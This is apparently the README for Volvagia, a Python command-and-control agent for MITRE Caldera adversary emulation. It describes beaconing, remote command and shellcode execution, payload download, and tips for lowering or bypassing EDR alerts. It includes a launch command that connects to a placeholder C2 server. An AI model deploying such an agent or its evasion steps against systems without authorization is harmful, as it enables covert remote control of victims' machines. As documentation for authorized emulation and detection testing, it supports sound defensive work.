# Volvagia

**Volvagia** is a Python HTTP agent for [MITRE Caldera](https://caldera.readthedocs.io/en/latest/How-to-Build-Agents.html). It implements the same beacon protocol as Sandcat without shipping a Go binary—useful for **adversary emulation**, **purple team**, **CTF prep**, and **endpoint detection testing** in **authorized lab environments only**.

> Previous working name: *LabBeacon* (`labbeacon`). There was no `lab recon` string in code—only LabBeacon branding, now replaced by Volvagia.

**Version:** `1.0.0` (see `volvagia/__init__.py`)

---

## What Volvagia does

| Capability | Description |
|------------|-------------|
| **HTTP C2** | `POST /beacon` with base64 JSON profile; receives sleep, watchdog, instructions |
| **Agent registration** | Appears under **Campaigns → Agents** like Sandcat (no Caldera plugin required) |
| **Execute abilities** | Runs Caldera operation links and returns base64 stdout/stderr |
| **Payload download** | `POST /file/download` for ability payloads into `%LOCALAPPDATA%\Volvagia\payloads` |
| **Bootstrap skip** | By default **does not run** Caldera’s PowerShell history-clear bootstrap (reduces noisy AMP T1070.003 on check-in) |
| **Executors** | See table below |

### Executors

| Name | Platform | Behavior |
|------|----------|----------|
| `psh` | Windows | `powershell.exe -NoProfile -Command …` |
| `cmd` | Windows | `cmd.exe /c …` |
| `sh` | Linux/macOS | `/bin/sh -c …` |
| `proc` | All | Direct process create (Sandcat-compatible): `exec-background`, `del`/`rm`, no shell |
| `shellcode_amd64` | Windows 64-bit | Hex shellcode → VirtualAlloc / thread (Stockpile shellcode abilities) |

### Not implemented (vs full Sandcat)

- `/file/upload` (exfiltration abilities)
- Deadman abilities on kill
- Alternate C2 (DNS, Gist, P2P), `donut`, `pwsh`, `native`, Manx/Ragdoll
- TLS client cert / custom Caldera plugin GUI

---

## Requirements

- **Python 3.10+** on the target host (stdlib only—no `pip install` for the agent)
- **MITRE Caldera** with HTTP contact reachable from the target (e.g. `http://10.16.1.19:8888`)
- Caldera **group** and **platform** must match your operation (typically `red` + `windows`)
- Abilities must use executors listed above

### Caldera server tips

1. Set `app.contact.http` to an address the **victim** can reach (not `localhost` on the victim).
2. Clear **Bootstrap Abilities** in **Campaigns → Agents → Agent settings** (or `bootstrap_abilities: []` in `conf/agents.yml` while Caldera is stopped).
3. Assign adversaries whose Windows steps use `psh`, `cmd`, or `proc` (and `shellcode_amd64` only when testing those abilities).

---

## Quick start (Windows lab VM)

1. Unzip this folder anywhere, e.g. `C:\Lab\volvagia-agent\`
2. Open PowerShell in that folder (**the folder must contain the `volvagia` package directory**).
3. Run:

```powershell
python --version
python -m volvagia -server http://YOUR_CALDERA_IP:8888 -group red -v
```

4. In Caldera: **Campaigns → Agents** — confirm check-in and executors.
5. Run an operation against group `red`.

### CLI flags

| Flag | Purpose |
|------|---------|
| `-server` | Caldera base URL (required) |
| `-group` | Agent group (default `red`) |
| `-platform` | `windows` / `linux` / `darwin` |
| `-executors` | Override default executor list |
| `-paw` | Fixed agent ID |
| `-userAgent` | HTTP User-Agent on beacons |
| `-v` | Verbose logging |
| `-insecure` | Skip TLS verification (HTTPS C2) |
| `-allow-bootstrap` | Allow Caldera history-clear bootstrap (default: **skipped**) |

### Optional PyInstaller binary

```powershell
pip install pyinstaller
pyinstaller --onefile --name volvagia-win -m volvagia
.\dist\volvagia-win.exe -server http://YOUR_CALDERA_IP:8888 -v
```

---

## Protocol summary (for developers)

1. **Beacon in:** base64(JSON profile with `paw`, `server`, `platform`, `executors`, `host`, etc.)
2. **Beacon out:** base64(JSON with `paw`, `sleep`, `watchdog`, `instructions` as nested JSON strings)
3. **Per instruction:** decode command, optional payload download, run executor, beacon again with `results[]`
4. **Result fields:** `id`, base64 `output`/`stderr`, `exit_code`, `status`, `pid`

Reference: [How to Build Agents](https://caldera.readthedocs.io/en/latest/How-to-Build-Agents.html)

---

## Project layout

```text
volvagia-agent/
  README.md              ← you are here
  .gitignore
  volvagia/
    __init__.py            version
    __main__.py            CLI entry: python -m volvagia
    agent.py               Main loop
    profile.py             Caldera agent profile
    http_client.py         Beacon + payload download
    executor.py            Executor dispatch
    bootstrap.py           Skip default history-clear bootstrap
    exec_proc.py           proc executor
    exec_shellcode.py      shellcode_amd64 (Windows)
```

---

## Packaging / zip this agent

Zip the **`volvagia-agent`** folder (include `volvagia/` and `README.md`). Exclude `__pycache__`, `.git`, and `dist/` if present.

Example (PowerShell):

```powershell
Compress-Archive -Path "C:\path\to\volvagia-agent\*" -DestinationPath volvagia-agent.zip
```

On the target: extract and run from the extracted directory.

---

## Legal / scope

Use only on systems and networks you own or have **written authorization** to test. Volvagia is for **defensive research**, Caldera adversary emulation, and detection validation—not unauthorized access.

MIT License — see repository notice; authors assume no liability for misuse.

---

## EDR / Cisco Secure Endpoint notes

- Volvagia runs as **python.exe** (or your PyInstaller binary), not Sandcat—signatures differ.
- **proc** and **shellcode** abilities are high-signal; expect behavioral alerts when testing TTPs.
- Use lab **audit** or **scoped exclusion** policies when you need stable C2; use **Protect** when measuring prevention.